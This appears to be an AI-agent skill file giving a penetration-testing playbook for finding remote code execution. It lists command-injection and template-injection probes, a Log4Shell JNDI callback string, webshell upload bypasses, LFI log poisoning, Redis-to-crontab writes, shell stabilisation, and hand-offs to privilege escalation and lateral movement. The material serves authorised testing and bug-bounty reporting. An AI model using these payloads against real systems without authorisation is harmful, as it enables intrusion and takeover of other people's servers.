---
name: rce-anything
description: "RCE hunting: injection, SSTI, webshell, deserialization, EL, upload chains"
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
metadata:
  hermes:
    tags: [skills, security, rce, exploitation]
    related_skills: [web-exploitation, deserialization, ssrf-cloud-deepdive, infra-pentest]
---

# RCE Anything

Adaptive remote-code-execution playbook. Goal: from whatever recon already found, pick the RCE vector the target actually exposes, get code execution, and prove it with reproducible evidence. Content types this covers: command/OS injection, SSTI, expression-language injection, file-upload webshells, LFI-to-RCE (log poisoning / session files), known CVE exploitation of exposed services, CI/CD & build-system injection, and deserialization (see `skills/deserialization` for the deep dive).

## When to Use
- Recon or a prior finding surfaced: a file-upload endpoint, a template-rendered page, a parameter that reaches a shell/template/expression evaluator, an exposed admin panel or build runner, an outdated service fingerprint (Tomcat, Jenkins, WebLogic, Spring, Log4j), or a file-read primitive (LFI/SSRF) that can be escalated.

## Procedure

1. **Inventory RCE-relevant surface from verified notes.** Grep notes for: upload endpoints (extensions/MIME handled?), template engines (Jinja2, Twig, Velocity, Freemarker, Thymeleaf, ERB, EJS/JSP), features that exec (ping/export/convert/import, PDF/image processing with ImageMagick/ffmpeg, office converters), admin panels, build hooks (Jenkins/GitLab CI/webhooks), service versions from banners.
   *Check:* a table exists mapping each surface → candidate vector(s).

2. **Probe injection candidates cheaply first.** Command injection: `; id`, `$(id)`, backticks, newline `%0a id` in every parameter that feeds exec paths (also inside JSON/XML fields); blind detection via time `; sleep 8` and DNS/OOB callback (unique subdomain per param, e.g. `<param>.<token>.oast.example`). SSTI: `{{7*7}}` → `49`, `${7*7}`, `<%= 7*7 %>`, `{{7*'7'}}` → 7777 (Jinja2 vs Twig fingerprint). EL: `#{7*7}`. Log4Shell: `${jndi:ldap://<token>.oast.example/x}`.
   *Check:* for each response containing computed output or OOB callback, the raw request+response pair is saved with the param identified.

3. **Upload-to-webshell chain.** Fingerprint what the server executes (PHP/ASPX/JSP) vs what it accepts. Try extension bypasses per handler: `shell.php` → `.php5/.phtml/.phar`, trailing dot/space (`shell.php.` on IIS), double extension (`shell.jpg.php`), `.htaccess`/`web.config` upload to map, MIME/type juggling, image polyglot (GIF header + code), path traversal in the filename to land in a web-root dir, and ZIP/CSV import features that extract to disk. Then locate the file (response path, guessed dir) and trigger it.
   *Check:* `?cmd=id` (or equivalent) output captured; note whether content-type processing or a WAF blocked it, and which bypass won.

4. **Escalate file-read primitives.** LFI: `/proc/self/environ`, `/proc/self/fd`, log poisoning (nginx/apache access log via spoofed User-Agent, then include the log), PHP session files (`/tmp/sess_*`), `php://filter` chains for source disclosure that reveals new exec paths. SSRF-to-RCE: cloud metadata creds → API action (see `skills/ssrf-cloud-deepdive`), internal-only services (Jenkins Script Console, Spring Boot Actuator `/env` + H2 console, Redis unauth → crontab/webshell write via CRLF in `gopher://`).
   *Check:* each escalation attempt recorded CONFIRMED (code output shown) or REJECTED (error quoted); rejected ones deleted from the report draft.

5. **Known-CVE route for fingerprinted services.** Match banner/version against a CVE list and test the specific exploit request verbatim (Tomcat PUT, WebLogic deserialization endpoints, Jenkins unauth script/router endpoints, Spring4Spel, ActiveMQ, Confluence OGNL). One version check decides the candidate — don't spray every CVE.
   *Check:* exploit response contains the marker (e.g. `id` output in an XML body); if patched, note the exact status/error as evidence.

6. **Stabilize and characterize the shell.** Upgrade to a stable interactive shell (`python3 -c 'import pty;pty.spawn("/bin/bash")'`, Ctrl-Z `stty raw -echo; fg`), record `id`, `hostname`, `ip a`, network reachability of other segments — that decides pivoting (`skills/network-pivot`) and privesc (`skills/infra-pentest`). Maintain the access note: exact request, payload, shell type, cleanup state.
   *Check:* notes contain one reproducible "from request X to shell Y" path.

## Pitfalls
- `49`/`7777` in a response can be echoed input, not template math — confirm SSTI with a payload that has side effects or reads config (`{{ config }}`, `{{ ''.__class__.__mro__ }}`).
- OOB callbacks: one unique subdomain per parameter or you can't attribute the hit; also cache DNS results — re-run after 60s before calling it a finding.
- Webshell content-type matters: a PHP file served as text/plain by an nginx location block never executes — test the actual URL path the app returns, not your guess.
- WAFs log but don't block encoded variants; conversely a 200 on a poison attempt doesn't mean the include happened — always trigger and read output.
- Blind RCE via time delay: re-measure a no-payload baseline of the same endpoint; slow endpoints fake 5–8s "hits".

## Verification (MANDATORY)
1. Reproduce from zero in a fresh session: replay the winning request verbatim and quote the raw code-execution output (tool-UI summaries don't count).
2. Negative control: send the same request with an inert payload (`{{7*7}}` replaced by `{{7*8}}` must show 56 not 49; `cmd=id` replaced by `cmd=nothing`) — proves the check distinguishes execution from echo.
3. Artifact check: webshell/OOB callback re-fired after 60s and after re-login — CDN cache and stale sessions fake success; the shell is re-spawned, not assumed alive.
4. Classify every finding: CONFIRMED (raw evidence quoted, reproducible) or REJECTED (exact error quoted). Delete rejected items from the report draft before it goes to `skills/bug-bounty-reporting`.

## Handoff
- Got code exec on a host → `skills/infra-pentest` (privesc) then `skills/network-pivot` (lateral movement).
- Creds/tokens found on the box or in leaked source → `skills/password-attacks`.
- Need to keep working through a proxy on the internal net → `skills/network-pivot`.
- Report the chain → `skills/bug-bounty-reporting` (verified notes file is the contract).

## Scripts
- `scripts/ssti_fingerprint.py` - fingerprint the template engine from a probe response body. Matches computed outputs for Jinja2/Twig (distinguishing probe `{{7*'7'}}`: 7777 = Jinja2, 49 = Twig), JSP EL, ERB, Velocity, Freemarker, Mako, Smarty, Pebble; prints the engine verdict plus per-engine RCE payload hints. Usage: `python3 ssti_fingerprint.py --body '<response>' [--probe "{{7*'7'}}"]` (or pipe body via stdin). Exit 1 = no engine matched (negative control - static echo is not execution; confirm with `{{8*7}}` -> 56). Tested: Jinja2 (7777), Twig (49-only), ERB matched; unmatched body exits 1.
